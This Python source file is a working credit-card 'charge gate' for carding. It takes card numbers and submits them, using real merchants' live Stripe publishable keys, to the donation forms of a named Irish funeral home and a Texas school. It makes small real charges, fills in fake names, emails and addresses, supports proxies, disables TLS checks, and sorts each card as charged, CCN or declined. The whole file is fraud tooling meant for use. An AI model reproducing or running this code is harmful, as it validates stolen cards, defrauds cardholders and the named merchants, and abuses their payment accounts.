"""
Stripe Merchant Charge Gate
Creates Payment Method via Stripe API, then submits to merchant donation form.
Uses the wp_full_stripe pattern found in working leaked gates.
This performs ACTUAL CHARGES through real merchant donation forms.
"""

import requests
import random
import string
from typing import Tuple
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


# Verified working merchant configurations with PK keys and donation endpoints
# Format: (pk_key, site_url, ajax_endpoint, form_name, amount)
VERIFIED_MERCHANTS = [
    # Corrigan Funerals - Ireland (0.50 EUR)
    {
        "pk_key": "pk_live_51IGU0GIHh0fd2MZ32oi6r6NEUMy1GP19UVxwpXGlx3VagMJJOS0EM4e6moTZ4TUCFdX2HLlqns5dQJEx42rvhlfg003wK95g5r",
        "site": "https://www.corriganfunerals.ie",
        "ajax": "/cfajax",
        "form_name": "pay-funeral-account",
        "amount": "0.50",
        "name": "Corrigan Funerals"
    },
    # Texas Southern Academy (0.50 USD)
    {
        "pk_key": "pk_live_51LTAH3KQqBJAM2n1ywv46dJsjQWht8ckfcm7d15RiE8eIpXWXUvfshCKKsDCyFZG48CY68L9dUTB0UsbDQe32Zn700Qe4vrX0d",
        "site": "https://texassouthernacademy.com",
        "ajax": "/wp-admin/admin-ajax.php",
        "form_name": "donate",
        "amount": "0.50",
        "name": "Texas Southern Academy"
    },
]

# Track failed merchants this session
_failed_merchants = set()


def _random_string(length: int = 6) -> str:
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=length))


def _random_email() -> str:
    names = ["john", "jane", "mike", "sarah", "david", "emma", "chris", "alex"]
    domains = ["gmail.com", "yahoo.com", "outlook.com", "proton.me"]
    return f"{random.choice(names)}{random.randint(100, 999)}@{random.choice(domains)}"


def _create_payment_method(session: requests.Session, pk_key: str, 
                           card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                           name: str) -> Tuple[str, dict]:
    """
    Create Stripe Payment Method using the merchant's PK key.
    Returns (pm_id or error, response_json)
    """
    # Ensure 2-digit year
    if len(card_yer) == 4:
        card_yer = card_yer[2:]
    
    headers = {
        'authority': 'api.stripe.com',
        'accept': 'application/json',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
    }
    
    data = (
        f'type=card&billing_details[name]={name}'
        f'&card[number]={card_num}&card[cvc]={card_cvc}'
        f'&card[exp_month]={card_mon}&card[exp_year]={card_yer}'
        f'&guid=NA&muid=NA&sid=NA'
        f'&payment_user_agent=stripe.js%2Fc264a67020%3B+stripe-js-v3%2Fc264a67020%3B+card-element'
        f'&key={pk_key}'
    )
    
    try:
        response = session.post('https://api.stripe.com/v1/payment_methods', 
                               headers=headers, data=data, timeout=30, verify=False)
        result = response.json()
        
        if 'error' in result:
            error = result['error']
            code = error.get('code', '')
            message = error.get('message', '')
            decline_code = error.get('decline_code', '')
            
            # Parse error types
            if code == 'incorrect_cvc' or 'cvc' in message.lower():
                return "CCN", result
            elif code == 'expired_card':
                return "EXPIRED", result
            elif code == 'card_declined':
                return f"DECLINED:{decline_code or 'generic'}", result
            elif code == 'incorrect_number' or 'incorrect' in message.lower() or 'invalid' in message.lower():
                return "INVALID", result
            elif 'rate limit' in message.lower():
                return "RATE_LIMITED", result
            else:
                return f"ERROR:{message[:30]}", result
        
        if 'id' in result:
            return result['id'], result
        
        return "NO_PM", result
        
    except Exception as e:
        return f"ERROR:{str(e)[:30]}", {}


def _submit_to_merchant(session: requests.Session, merchant: dict, pm_id: str, 
                        email: str, name: str) -> Tuple[str, bool]:
    """
    Submit payment method to merchant's donation form.
    Returns (result_message, is_charge_success)
    """
    headers = {
        'authority': merchant['site'].replace('https://', '').replace('http://', ''),
        'accept': 'application/json, text/javascript, */*; q=0.01',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'origin': merchant['site'],
        'referer': f"{merchant['site']}/donation/",
        'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        'x-requested-with': 'XMLHttpRequest',
    }
    
    data = {
        'action': 'wp_full_stripe_inline_donation_charge',
        'wpfs-form-name': merchant['form_name'],
        'wpfs-form-get-parameters': '%7B%7D',
        'wpfs-custom-amount': 'other',
        'wpfs-custom-amount-unique': merchant['amount'],
        'wpfs-donation-frequency': 'one-time',
        'wpfs-billing-name': name,
        'wpfs-billing-address-country': 'US',
        'wpfs-billing-address-line-1': f'{random.randint(100, 9999)} Main St',
        'wpfs-billing-address-line-2': '',
        'wpfs-billing-address-city': 'New York',
        'wpfs-billing-address-state': '',
        'wpfs-billing-address-state-select': 'NY',
        'wpfs-billing-address-zip': f'{random.randint(10001, 99999)}',
        'wpfs-card-holder-email': email,
        'wpfs-card-holder-name': name,
        'wpfs-stripe-payment-method-id': pm_id,
    }
    
    # Also add custom inputs for sites that require them
    data['wpfs-custom-input[]'] = [name, name, name]
    
    try:
        ajax_url = merchant['site'] + merchant['ajax']
        response = session.post(ajax_url, headers=headers, data=data, timeout=30, verify=False)
        
        if response.status_code != 200:
            return f"HTTP {response.status_code}", False
        
        try:
            result = response.json()
            message = result.get('message', result.get('msg', str(result)))
            success = result.get('success', False)
            
            # Parse response
            msg_lower = message.lower() if isinstance(message, str) else str(message).lower()
            
            if success or 'thank' in msg_lower or 'success' in msg_lower or 'charged' in msg_lower:
                return f"CHARGED ${merchant['amount']} ✅", True
            elif 'declined' in msg_lower or 'decline' in msg_lower:
                return f"DECLINED - {message[:50]}", False
            elif 'cvc' in msg_lower or 'cvv' in msg_lower or 'security' in msg_lower:
                return "CCN", False
            elif 'expired' in msg_lower:
                return "DECLINED - Expired", False
            elif 'insufficient' in msg_lower:
                return "DECLINED - Insufficient Funds", False
            else:
                return message[:60] if isinstance(message, str) else str(message)[:60], False
                
        except ValueError:
            # Not JSON, check text
            text = response.text.lower()
            if 'success' in text or 'thank' in text:
                return f"CHARGED ${merchant['amount']} ✅", True
            return f"DECLINED - {response.text[:50]}", False
            
    except Exception as e:
        return f"ERROR - {str(e)[:40]}", False


def _get_working_merchant() -> dict:
    """Get a merchant that hasn't failed this session"""
    available = [m for m in VERIFIED_MERCHANTS if m['name'] not in _failed_merchants]
    if not available:
        # Reset if all failed
        _failed_merchants.clear()
        available = VERIFIED_MERCHANTS
    return random.choice(available)


def stripe_merchant_charge(card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                           proxy: str = None) -> Tuple[str, bool]:
    """
    Stripe merchant charge gate.
    Creates payment method then submits to real donation form.
    Returns (result_message, proxy_alive)
    """
    session = requests.Session()
    session.verify = False
    
    # Apply proxy if provided
    if proxy:
        try:
            parts = proxy.split(":")
            if len(parts) == 4:
                proxy_url = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
            else:
                proxy_url = f"http://{parts[0]}:{parts[1]}"
            session.proxies.update({"http": proxy_url, "https": proxy_url})
        except Exception:
            pass
    
    # Get random name/email
    first_names = ["John", "Jane", "Michael", "Sarah", "David", "Emma", "Chris", "Alex"]
    last_names = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Davis", "Miller", "Wilson"]
    name = f"{random.choice(first_names)} {random.choice(last_names)}"
    email = _random_email()
    
    # Get working merchant
    merchant = _get_working_merchant()
    
    # Step 1: Create payment method with merchant's PK key
    pm_result, pm_data = _create_payment_method(
        session, merchant['pk_key'],
        card_num, card_mon, card_yer, card_cvc,
        name
    )
    
    # Handle payment method creation errors
    if not pm_result.startswith('pm_'):
        if pm_result == "CCN":
            return "CCN - Security Code Issue", True
        elif pm_result == "EXPIRED":
            return "DECLINED - Card Expired", True
        elif pm_result.startswith("DECLINED:"):
            decline_code = pm_result.split(":")[1]
            return f"DECLINED - {decline_code}", True
        elif pm_result == "INVALID":
            return "DECLINED - Invalid Card", False
        else:
            return f"DECLINED - {pm_result}", False
    
    # Step 2: Submit to merchant donation form
    charge_result, charge_success = _submit_to_merchant(
        session, merchant, pm_result, email, name
    )
    
    if charge_success:
        return f"{charge_result} via {merchant['name']}", True
    else:
        # Mark merchant as potentially failing
        if "HTTP" in charge_result or "ERROR" in charge_result:
            _failed_merchants.add(merchant['name'])
        return charge_result, True


def check(card_num: str, card_mon: str, card_yer: str, card_cvc: str, 
          proxy: str = None) -> Tuple[str, bool]:
    """Alias for stripe_merchant_charge - compatible with gate interface"""
    return stripe_merchant_charge(card_num, card_mon, card_yer, card_cvc, proxy)


# For transferto.py compatibility
def stripe_merchant_charge_check(card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                                  site: str = None, proxy: str = None) -> Tuple[str, bool]:
    """Wrapper for use in transferto.py"""
    return stripe_merchant_charge(card_num, card_mon, card_yer, card_cvc, proxy)


if __name__ == "__main__":
    print("Testing Stripe Merchant Charge Gate")
    print("=" * 50)
    
    # Test with a test card
    test_card = "4242424242424242|12|27|123"
    parts = test_card.split("|")
    
    result, proxy_ok = stripe_merchant_charge(parts[0], parts[1], parts[2], parts[3])
    print(f"Card: {parts[0][:6]}...{parts[0][-4:]}")
    print(f"Result: {result}")
    print(f"Proxy: {'OK' if proxy_ok else 'Failed'}")
